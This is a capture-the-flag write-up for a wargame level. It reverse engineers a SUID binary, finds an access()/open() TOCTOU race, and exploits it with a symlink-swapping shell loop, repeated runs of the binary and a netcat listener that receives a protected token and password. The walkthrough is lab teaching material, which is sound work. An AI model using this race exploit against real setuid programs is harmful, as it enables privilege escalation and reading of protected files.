## 🧩 Solution

### 1️⃣ Inspect the directory

Start by listing the files:

```bash id="l10a1"
ls -l
```

Output:

```id="l10a2"
-rwsr-sr-x+ 1 flag10 level10 10817 Mar  5  2016 level10
-r-  1 flag10 flag10     26 Mar  5  2016 token
```

Observations:

* `level10` is a **SUID binary** owned by `flag10`
* The `token` file is readable **only by `flag10`**
* Because of the **SUID bit**, the binary executes with `flag10`’s privileges


### 2️⃣ Understand the program behavior

Run the binary without arguments:

```bash id="l10a3"
./level10
```

Output:

```id="l10a4"
./level10 file host
    sends file to host if you have access to it
```

Try reading the token directly:

```bash id="l10a5"
./level10 token level10
```

Output:

```id="l10a6"
You don't have access to token
```

The program checks whether you have permission before sending the file.


### 3️⃣ Reverse engineer the binary

Ghidra analysis shows the following logic:

```c id="l10a7"
iVar2 = access(filename, R_OK);
...
iVar3 = open(filename, O_RDONLY);
```

### 🔎 Why is this vulnerable?

* `access()` checks file permissions using the **real UID**
* `open()` executes using the **effective UID** (due to SUID)
* There is a time gap between the check and the use

This creates a classic **TOCTOU (Time-Of-Check to Time-Of-Use)** race condition.

If we change the file between the `access()` check and the `open()` call, we can bypass the restriction.


### 4️⃣ Exploit the race condition

#### Step 1 — Rapidly switch a symlink

In one terminal, run:

```bash id="l10a8"
while true; do
    ln -sf ~/level10 /tmp/flag10
    ln -sf ~/token /tmp/flag10
done
```

This continuously switches `/tmp/flag10` between:

* A readable file (`level10`)
* The protected file (`token`)


#### Step 2 — Trigger the vulnerable binary

In another terminal, repeatedly execute:

```bash id="l10a9"
while true; do
    ./level10 /tmp/flag10 127.0.0.1
done
```


#### Step 3 — Listen for the connection

On your host machine, listen on port 6969:

```bash id="l10a10"
nc -l 6969
```

Eventually, the race condition succeeds:

* `access()` checks the readable file
* The symlink switches
* `open()` opens the protected `token` file

You will receive:

```id="l10a11"
woupa2yuojeeaaed06riuj63c
```


### 5️⃣ Switch to `flag10` and retrieve the flag

Switch users:

```bash id="l10a12"
su flag10
```

Enter the recovered password:

```id="l10a13"
woupa2yuojeeaaed06riuj63c
```

Then run:

```bash id="l10a14"
getflag
```

Output:

```id="l10a15"
Check flag. Here is your token : <flag_token>
```